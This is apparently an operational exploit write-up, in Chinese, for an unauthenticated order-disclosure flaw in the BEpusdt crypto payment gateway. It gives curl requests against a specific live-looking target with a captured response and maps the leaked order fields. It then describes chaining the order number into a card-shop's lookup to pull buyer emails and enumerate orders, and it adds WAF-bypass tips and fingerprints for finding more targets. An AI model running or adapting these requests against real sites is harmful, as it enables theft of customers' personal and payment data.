# BEpusdt（Go 版 Epusdt）收款网关 /api/v1/pay/info 未授权读单

## 0. 前置条件
- 目标暴露 BEpusdt 收银台（特征：`/pay/checkout/<trade_id>` 页面，页面标题/文案为 BEpusdt 收银台；API 前缀 `/api/v1/pay/`）。
- 持有任意一个 `trade_id`：18 位 base62，大小写敏感。来源——收银台 URL、支付跳转的 `redirect_url`、付款二维码解码、客服/分享链接。
- 无需登录态、Cookie、Bearer、签名、IP 白名单。

## 1. 核心请求：trade_id → 整单详情
```bash
T=https://be.guowaiid.com
TID=Nm5WRJoXp7KB5pdeKM
curl -sk -X POST -H 'Content-Type: application/json' \
     -d "{\"trade_id\":\"$TID\"}" "$T/api/v1/pay/info"
```
实测响应（HTTP 200）：
```json
{"data":{"actual_amount":"112.74","fiat":"CNY","money":"752","name":"DJ20261113025924508348",
"order_id":"DJP20261113025927152473",
"redirect_url":"https://guowaiid.com/pay?bepusdt_return=1&biz_type=order&guest=1&order_no=DJ20261113025924508348",
"status":3,"token":"<REDACTED>","trade_id":"Nm5WRJoXp7KB5pdeKM",
"trade_type":"usdt.trcontrol channel0"},"status_code":200}
```

## 2. 字段映射（拿到的信息）
| 字段 | 含义 |
|---|---|
| data.order_id | 支付网关/商户侧订单号 |
| data.name | 商户订单号（与发卡站侧同名） |
| data.redirect_url | 支付完成回跳地址，其中 `order_no=` 即**发卡站订单号** |
| data.money | 法币应付金额 |
| data.actual_amount | 实际加密货币收款金额 |
| data.fiat | 法币币种 |
| data.token | 收款地址/钱包标识（BEpusdt 内部标识） |
| data.status / created_at / expired_at | 订单状态与创建、过期时间 |
| data.trade_type | 支付通道（如 `usdt.trcontrol channel0`） |

## 3. 阴性对照（判定真实的必要条件）
```bash
curl -sk -X POST -H 'Content-Type: application/json' -d '{"trade_id":"1"}' "$T/api/v1/pay/info"
# → {"message":"order not found","status_code":400}
```

## 4. 同源扩展：收银台页面本身免鉴权
```bash
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' "$T/pay/checkout/$TID"
# → 200 17795  （BEpusdt 收银台 HTML，页面 JS 再调 /api/v1/pay/info 渲染订单）
```

## 5. 源码对照（为什么成立）
GitHub `v03413/BEpusdt`，`app/handler/epusdt/epusdt.go` 的 `Info()`：仅按 `trade_id` 调 `loadPayOrder(trade_id)` 后直接返回订单结构体，未做任何调用方身份、会话归属、trade_id 与请求方绑定校验。`app/router/epusdt.go` 将该 handler 挂在 `/api/v1/pay/info`，无中间件鉴权。

## 6. 利用链价值
trade_id → 订单详情 → `redirect_url` 里的发卡站 `order_no` → 用发卡站侧订单查询接口（如 `/detail-order-sn/<sn>` 这类免鉴权查单口）读全单，得到买家邮箱、商品、金额、状态，把支付网关与发卡站两边数据关联，为后续订单号枚举/商品库存定位提供锚点。

## 7. 失败常见原因
- `order not found`：trade_id 不存在、已被清理或写错（base62 大小写敏感，18 位）。
- 返回 HTML/拦截页：前置 WAF 拦 POST JSON，换源站端口直连或改 Content-Type。
- 接口 404：目标是旧版 Epusdt（PHP/Echo），该版本无 `/api/v1/pay/info`，改打 `/pay/checkout-counter/<trade_id>`。
- `data` 字段大面积为空：该单未进入支付态，换一笔已提交金额的订单。

## 8. 同族指纹速查
- BEpusdt（Go）：`/api/v1/pay/info`（POST JSON）、`/pay/checkout/<18位trade_id>`、`/api/v1/config`。
- Epusdt（PHP/Echo 旧版）：`/pay/checkout-counter/<trade_id>`、`/pay/epusdt/return_url`。
- 判定顺序：先 GET `/pay/checkout/<trade_id>` 看是否 200 且页面含 `checkout`；再试 ①②③。